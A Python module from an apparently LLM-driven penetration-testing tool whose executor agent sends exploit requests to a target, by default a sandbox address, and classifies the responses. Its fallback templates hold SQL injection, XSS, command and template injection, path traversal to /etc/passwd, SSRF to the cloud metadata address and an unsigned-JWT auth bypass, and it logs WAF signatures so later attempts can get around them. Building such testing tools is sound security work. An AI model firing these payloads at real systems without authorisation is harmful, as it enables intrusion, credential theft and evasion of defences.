"""
agents/agent4_executor_evaluator.py — Session 10: Executor + Evaluator

One agent that calls the httpx tool directly. No separate "agent" for
the tool call — the httpx call is just a function.

Logs attempt immediately regardless of outcome, then reasons about the
response with explicit failure classification via LLM.
"""

from __future__ import annotations

import json
import logging
import os
import re
import uuid
from datetime import datetime, timezone
from typing import Any, Optional, Callable

try:
    from backend.services.llm_client import get_llm_client
except ImportError:
    get_llm_client = None

from backend.services.memory.attack_memory import AttackMemoryStore
from backend.services.preflight.secret_scrubber import scrub_prompt_chunk
from backend.models.agent_outputs import (
    Agent3Output,
    Agent4Output,
    AttackAttempt,
    AttackResult,
    ExploitPlan,
    ExploitStep,
    FailureClass,
    PivotReasoning,
    RawResponse,
    get_tool_for_agent,
)
from backend.services.tools.dynamic_probes.cerebras_client import extract_raw_text, call_llm, extract_tool_call
from backend.services.tools.httpx_runner import RequestSpec, send_payload

logger = logging.getLogger(__name__)


# ─────────────────────────────────────────────────────────────
# Evaluation Tool Schema (forces structured classification)
# ─────────────────────────────────────────────────────────────

EVAL_TOOL = {
    "name": "classify_exploit_result",
    "description": "Classify the result of an exploit attempt",
    "input_schema": {
        "type": "object",
        "properties": {
            "result": {
                "type": "string",
                "enum": ["success", "partial", "failure_not_vulnerable", "failure_infra_blocked"],
                "description": (
                    "success: application confirmed vulnerable. "
                    "partial: some indicators but not confirmed. "
                    "failure_not_vulnerable: code path is not exploitable. "
                    "failure_infra_blocked: WAF/rate limiting/auth blocked the attempt."
                ),
            },
            "failure_class": {
                "type": "string",
                "enum": ["not_vulnerable", "infra_blocked", "needs_auth", "partial_match", "timeout", "rate_limited"],
                "description": "Specific failure classification for memory tracking",
            },
            "failure_reason": {
                "type": "string",
                "description": "Detailed explanation of why this classification was chosen",
            },
            "response_indicators": {
                "type": "array",
                "items": {"type": "string"},
                "description": "Specific response patterns that inform this classification",
            },
            "infra_indicators": {
                "type": "array",
                "items": {"type": "string"},
                "description": "WAF signatures, rate limit headers, auth challenges observed",
            },
            "evidence": {
                "type": "string",
                "description": "Captured evidence if success or partial (sanitized)",
            },
            "should_retry": {
                "type": "boolean",
                "description": "Whether Agent3 should re-plan with this new intel",
            },
            "retry_rationale": {
                "type": "string",
                "description": "If retrying, explain why this pivot is better than alternatives",
            },
        },
        "required": [
            "result", "failure_class", "failure_reason",
            "response_indicators", "infra_indicators",
            "evidence", "should_retry", "retry_rationale",
        ],
    },
}

EVAL_SYSTEM_PROMPT = """You are a penetration testing exploit evaluator. Before classifying the result, reason step by step:
1. Compare the expected_indicator against the actual response body and status code.
2. Check for security headers (WAF, CSP, Rate Limiting) that might have interfered with the payload.
3. Determine: was this attempt a block (failure_infra_blocked) or a genuine lack of vulnerability (failure_not_vulnerable)?
4. If it was a block, what specifically was blocked (e.g., specific string patterns, certain characters, or suspicious flow)?

This reasoning informs the attack_memory system to refine future attempts.

Classify this exploit attempt result:
- "success": application behaved in a way that confirms the vulnerability
- "partial": some indicators of vulnerability but not confirmed
- "failure_not_vulnerable": response indicates the code path is not exploitable
- "failure_infra_blocked": WAF, rate limiting, auth challenge, or other infrastructure blocked the attempt

You MUST use the classify_exploit_result tool. Do not respond in plain text."""


class Agent4ExecutorEvaluator:
    """
    Agent 4: Executor + Evaluator.
    
    Calls httpx tool directly, logs attempts immediately, then uses
    LLM to reason about the response with explicit failure classification.
    """
    
    def __init__(
        self,
        memory: AttackMemoryStore,
        api_key: Optional[str] = None,
        model: str = "claude-sonnet-4-20250514",
    ):
        self.memory = memory
        self.api_key = api_key or os.getenv("LLM_API_KEY") or os.getenv("ANTHROPIC_API_KEY", "")
        self.model = model
        
        if get_llm_client:
            try:
                self.client = get_llm_client(self.api_key)
            except Exception as e:
                logger.warning(f"Failed to initialize LLM client: {e}")
                self.client = None
        else:
            self.client = None
    
    async def execute(
        self,
        scan_id: str,
        agent3_output: Agent3Output,
        routes: Optional[list[dict]] = None,
        emit_fn: Optional[Callable] = None,
    ) -> Agent4Output:
        """
        Execute all plans from Agent 3 and evaluate results.
        """
        logger.info(
            "Agent 4: Executing %d plans (loop %d)",
            len(agent3_output.plans), agent3_output.loop_iteration,
        )
        
        all_attempts: list[AttackAttempt] = []
        all_pivots: list[PivotReasoning] = []
        successful_exploits: list[str] = []
        should_retry = False
        retry_context_parts: list[str] = []
        
        for plan in agent3_output.plans:
            attempts, pivots = await self._execute_plan(scan_id, plan, routes, emit_fn=emit_fn)
            all_attempts.extend(attempts)
            all_pivots.extend(pivots)
            
            # Check for successes
            for att in attempts:
                if att.result == AttackResult.SUCCESS:
                    successful_exploits.append(att.attempt_id)
            
            # Check if any failure suggests retry
            for att in attempts:
                if att.failure_class == FailureClass.INFRA_BLOCKED:
                    should_retry = True
                    retry_context_parts.append(
                        f"Plan {plan.plan_id} ({plan.attack_family}): "
                        f"infra blocked — {att.failure_reason[:100]}. "
                        f"Indicators: {', '.join(att.infra_indicators[:5])}"
                    )
                elif att.failure_class == FailureClass.NEEDS_AUTH:
                    should_retry = True
                    retry_context_parts.append(
                        f"Plan {plan.plan_id}: needs auth — {att.failure_reason[:100]}"
                    )
        
        # Don't retry if we already have successful exploits
        if successful_exploits:
            should_retry = False
        
        output = Agent4Output(
            scan_id=scan_id,
            timestamp=datetime.now(timezone.utc).isoformat(),
            attempts=all_attempts,
            pivot_reasoning=all_pivots,
            successful_exploits=successful_exploits,
            should_retry=should_retry,
            retry_context="\n".join(retry_context_parts) if retry_context_parts else None,
            loop_iteration=agent3_output.loop_iteration,
        )
        
        logger.info(
            "Agent 4 complete: %d attempts, %d successes, retry=%s",
            len(all_attempts), len(successful_exploits), should_retry,
        )
        
        return output
    
    async def _execute_plan(
        self,
        scan_id: str,
        plan: ExploitPlan,
        routes: Optional[list[dict]] = None,
        emit_fn: Optional[Callable] = None,
    ) -> tuple[list[AttackAttempt], list[PivotReasoning]]:
        """Execute a single exploit plan step-by-step."""
        attempts: list[AttackAttempt] = []
        pivots: list[PivotReasoning] = []
        
        for step in plan.steps:
            attempt = await self._execute_step(scan_id, plan, step, routes, emit_fn=emit_fn)
            attempts.append(attempt)
            
            # Record to memory immediately
            self.memory.record_attempt(scan_id, attempt)
            
            # If success, we're done with this plan
            if attempt.result == AttackResult.SUCCESS:
                logger.info(
                    "Exploit success: %s step %d → %s",
                    plan.plan_id, step.step_number, attempt.target,
                )
                break
            
            # If infra-blocked, pivot reasoning
            if attempt.failure_class == FailureClass.INFRA_BLOCKED:
                pivot = PivotReasoning(
                    from_plan_id=plan.plan_id,
                    reasoning=(
                        f"Step {step.step_number} blocked by infrastructure: "
                        f"{attempt.failure_reason}. "
                        f"Indicators: {', '.join(attempt.infra_indicators[:3])}"
                    ),
                    failure_analysis=attempt.failure_reason,
                    new_hypothesis=(
                        f"Need to bypass {', '.join(attempt.infra_indicators[:3])} "
                        f"to test {plan.attack_family} against {step.target}"
                    ),
                )
                pivots.append(pivot)
                
                # Try fallback if available
                if step.fallback:
                    logger.info("Trying fallback: %s", step.fallback)
                    # Continue to next step as a fallback attempt
                    continue
                else:
                    break
            
            # If not vulnerable, stop this plan
            if attempt.failure_class == FailureClass.NOT_VULNERABLE:
                pivot = PivotReasoning(
                    from_plan_id=plan.plan_id,
                    reasoning=(
                        f"Step {step.step_number} confirmed not vulnerable: "
                        f"{attempt.failure_reason}"
                    ),
                    failure_analysis=attempt.failure_reason,
                )
                pivots.append(pivot)
                break
        
        return attempts, pivots
    
    async def _execute_step(
        self,
        scan_id: str,
        plan: ExploitPlan,
        step: ExploitStep,
        routes: Optional[list[dict]] = None,
        emit_fn: Optional[Callable] = None,
    ) -> AttackAttempt:
        """Execute a single exploit step and evaluate the result."""
        attempt_id = f"att-{uuid.uuid4().hex[:8]}"
        
        # Build the request
        request = self._build_request(plan, step, routes)
        
        # Send payload (tool call — not an agent)
        logger.info(
            "Executing step %d: %s %s → %s",
            step.step_number, request.method, request.url, step.action,
        )
        raw_response = send_payload(request)
        
        # Create pending attempt
        attempt = AttackAttempt(
            attempt_id=attempt_id,
            timestamp=datetime.now(timezone.utc).isoformat(),
            plan_id=plan.plan_id,
            target=step.target,
            attack_type=step.action,
            attack_family=plan.attack_family,
            payload=json.dumps({
                "method": request.method,
                "url": request.url,
                "headers": request.headers,
                "body": request.body,
                "params": request.params
            }) if request.method != "GET" or request.params else request.url,
            result=AttackResult.FAILURE,  # Updated after evaluation
            response_code=raw_response.status_code,
            response_time_ms=raw_response.response_time_ms,
            response_body=raw_response.body[:2000] if raw_response.body else None,
        )
        
        # Evaluate the response
        evaluation = await self._evaluate_response(
            raw_response, plan, step, attempt, emit_fn=emit_fn
        )
        
        # Update attempt with evaluation
        attempt.result = evaluation["result"]
        attempt.failure_class = evaluation["failure_class"]
        attempt.failure_reason = evaluation["failure_reason"]
        attempt.infra_indicators = evaluation["infra_indicators"]
        attempt.response_indicators = evaluation["response_indicators"]
        attempt.evidence = evaluation.get("evidence")
        
        return attempt
    
    async def _evaluate_response(
        self,
        response: RawResponse,
        plan: ExploitPlan,
        step: ExploitStep,
        attempt: AttackAttempt,
        emit_fn: Optional[Callable] = None,
    ) -> dict[str, Any]:
        """
        Evaluate the HTTP response to classify the exploit result.
        Uses LLM if available, otherwise rule-based fallback.
        """
        if self.client:
            return await self._llm_evaluate(response, plan, step, emit_fn=emit_fn)
        
        return self._rule_based_evaluate(response, plan, step)
    
    async def _llm_evaluate(
        self,
        response: RawResponse,
        plan: ExploitPlan,
        step: ExploitStep,
        emit_fn: Optional[Callable] = None,
    ) -> dict[str, Any]:
        """Use Claude to evaluate the exploit response."""
        prompt, _ = scrub_prompt_chunk(f"""Evaluate this exploit attempt result.

## Attack Context
- Family: {plan.attack_family}
- Step: {step.action}
- Target: {step.target}
- Expected Indicator: {step.expected_indicator}

## HTTP Response
- Status Code: {response.status_code}
- Response Time: {response.response_time_ms}ms
- Headers: {json.dumps(dict(list(response.headers.items())[:15]), indent=2)}
- Body (first 3000 chars):
{response.body[:3000]}

{f'- Error: {response.error}' if response.error else ''}

Classify this result. Did the exploit succeed, partially succeed, or fail?
If it failed, was it because the target is genuinely not vulnerable, or because
infrastructure (WAF, rate limiting, auth) blocked the attempt?
""")
        
        try:
            tool = get_tool_for_agent("agent4_executor_evaluator")
            resp = await call_llm(
                model=self.model,
                max_tokens=1500,
                system=EVAL_SYSTEM_PROMPT,
                tools=[tool],
                tool_choice={"type": "function", "function": {"name": "classify_exploit_result"}},
                messages=[{"role": "user", "content": prompt}],
            )
            
            raw_text = extract_raw_text(resp)
            if emit_fn:
                await emit_fn("A4", "llm_raw_output", {
                    "message": "Eval reasoning output",
                    "payload": {"raw": raw_text}
                })
            
            raw_data = extract_tool_call(resp)
            if raw_data:
                return self._parse_evaluation(raw_data)
            
            logger.warning("LLM did not return tool call for evaluation")
        except Exception as e:
            logger.warning("LLM evaluation failed: %s", e)
        
        return self._rule_based_evaluate(response, plan, step)
    
    def _rule_based_evaluate(
        self,
        response: RawResponse,
        plan: ExploitPlan,
        step: ExploitStep,
    ) -> dict[str, Any]:
        """Rule-based response evaluation fallback."""
        body_lower = response.body.lower()
        result = AttackResult.FAILURE
        failure_class = FailureClass.NOT_VULNERABLE
        failure_reason = ""
        infra_indicators: list[str] = []
        response_indicators: list[str] = []
        evidence = None
        
        # Check for error/connection issues
        if response.error:
            failure_class = FailureClass.TIMEOUT
            failure_reason = response.error
            return {
                "result": result, "failure_class": failure_class,
                "failure_reason": failure_reason,
                "infra_indicators": infra_indicators,
                "response_indicators": response_indicators,
                "evidence": evidence,
            }
        
        # Check for WAF/rate limiting
        waf_headers = ["x-waf", "x-firewall", "x-block", "cf-ray", "server: cloudflare"]
        for header_name, header_val in response.headers.items():
            header_check = f"{header_name.lower()}: {header_val.lower()}"
            for waf in waf_headers:
                if waf in header_check:
                    infra_indicators.append(f"{header_name}: {header_val}")
        
        if response.status_code == 403 and infra_indicators:
            failure_class = FailureClass.INFRA_BLOCKED
            failure_reason = "WAF blocked request"
        elif response.status_code == 429:
            failure_class = FailureClass.RATE_LIMITED
            failure_reason = "Rate limited"
            infra_indicators.append("HTTP 429 Too Many Requests")
        elif response.status_code == 401:
            failure_class = FailureClass.NEEDS_AUTH
            failure_reason = "Authentication required"
            infra_indicators.append("HTTP 401 Unauthorized")
        
        # Check for success indicators based on attack family
        if plan.attack_family == "sqli":
            sql_indicators = [
                "sql", "mysql", "syntax error", "postgresql",
                "oracle", "sqlite", "you have an error",
            ]
            if any(ind in body_lower for ind in sql_indicators):
                result = AttackResult.PARTIAL
                response_indicators = [
                    ind for ind in sql_indicators if ind in body_lower
                ]
            if "union" in body_lower and len(response.body) > 500:
                result = AttackResult.SUCCESS
                evidence = response.body[:500]
        
        elif plan.attack_family == "xss":
            if "<script" in body_lower or "alert(" in body_lower:
                result = AttackResult.SUCCESS
                evidence = response.body[:300]
            elif "onerror=" in body_lower:
                result = AttackResult.SUCCESS
                evidence = response.body[:300]
        
        elif plan.attack_family == "rce":
            if "uid=" in response.body or "root:" in response.body:
                result = AttackResult.SUCCESS
                evidence = response.body[:300]
            elif "49" in response.body and "7*7" in step.action:
                result = AttackResult.SUCCESS
                evidence = "Template injection confirmed: 7*7=49"
        
        elif plan.attack_family == "path_traversal":
            if "root:" in response.body or "/etc/" in response.body:
                result = AttackResult.SUCCESS
                evidence = response.body[:300]
        
        elif plan.attack_family == "ssrf":
            if "169.254" in response.body or "metadata" in body_lower:
                result = AttackResult.SUCCESS
                evidence = response.body[:300]
        
        elif plan.attack_family == "auth_bypass":
            if response.status_code == 200 and step.expected_indicator:
                if step.expected_indicator.lower() in body_lower:
                    result = AttackResult.SUCCESS
                    evidence = response.body[:300]
        
        if result == AttackResult.FAILURE and not failure_reason:
            failure_reason = (
                f"No success indicators found. "
                f"Status: {response.status_code}, "
                f"Body length: {len(response.body)}"
            )
        
        return {
            "result": result,
            "failure_class": failure_class,
            "failure_reason": failure_reason,
            "infra_indicators": infra_indicators,
            "response_indicators": response_indicators,
            "evidence": evidence,
        }
    
    def _parse_evaluation(self, raw: dict) -> dict[str, Any]:
        """Parse LLM evaluation tool output into typed fields."""
        result_map = {
            "success": AttackResult.SUCCESS,
            "partial": AttackResult.PARTIAL,
            "failure_not_vulnerable": AttackResult.FAILURE,
            "failure_infra_blocked": AttackResult.FAILURE,
        }
        
        result_str = raw.get("result", "failure_not_vulnerable")
        
        return {
            "result": result_map.get(result_str, AttackResult.FAILURE),
            "failure_class": FailureClass(raw.get("failure_class", "not_vulnerable")),
            "failure_reason": raw.get("failure_reason", ""),
            "infra_indicators": raw.get("infra_indicators", []),
            "response_indicators": raw.get("response_indicators", []),
            "evidence": raw.get("evidence"),
        }
    
    def _build_request(
        self,
        plan: ExploitPlan,
        step: ExploitStep,
        routes: Optional[list[dict]] = None,
    ) -> RequestSpec:
        """Build an HTTP request from an exploit step."""
        target = step.target
        
        # If target looks like a file path, try to resolve it to a route
        if routes and ("/" in target or "\\" in target) and not target.startswith("http"):
            from backend.agents.agent1_context_intel import resolve_path_to_route
            resolved = resolve_path_to_route(target, routes)
            if resolved != "/":
                target = resolved
                logger.info("Resolved file path %s to route %s", step.target, target)

        # Check if target is just a path
        if not target.startswith("http"):
            # Default to sandbox IP if just a path
            ip = os.getenv("TARGET_IP", "172.28.0.2")
            port = os.getenv("TARGET_PORT", "80")
            target = f"http://{ip}:{port}{target}"
        
        # Priority 1: Use explicit dynamic fields from Agent 3
        has_dynamic = (
            hasattr(step, "payload") and 
            (step.payload or step.parameters or step.headers or step.method != "GET")
        )
        if has_dynamic:
            return RequestSpec(
                method=step.method,
                url=target,
                headers=step.headers or None,
                params=step.parameters,
                body=step.payload,
            )

        # Priority 2: Fallback to semi-hardcoded family templates
        method = "GET"
        body = None
        headers: dict[str, str] = {}
        params: dict[str, str] | None = None
        
        action_lower = step.action.lower()
        
        if plan.attack_family == "sqli":
            if "union" in action_lower:
                params = {"id": "1 UNION SELECT 1,2,3--"}
            elif "blind" in action_lower:
                params = {"id": "1 AND SLEEP(3)--"}
            else:
                params = {"id": "1' OR '1'='1"}
        
        elif plan.attack_family == "xss":
            if "event" in action_lower:
                params = {"q": '<img src=x onerror="alert(1)">'}
            else:
                params = {"q": "<script>alert(1)</script>"}
        
        elif plan.attack_family == "rce":
            if "template" in action_lower:
                params = {"input": "{{7*7}}"}
            else:
                params = {"cmd": ";id"}
        
        elif plan.attack_family == "path_traversal":
            params = {"file": "../../../etc/passwd"}
        
        elif plan.attack_family == "ssrf":
            params = {"url": "http://169.254.169.254/latest/meta-data/"}
        
        elif plan.attack_family == "auth_bypass":
            if "jwt" in action_lower:
                headers["Authorization"] = "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0."
            elif "idor" in action_lower:
                params = {"user_id": "1"}
        
        return RequestSpec(
            method=method,
            url=target,
            headers=headers or None,
            params=params,
            body=body,
        )
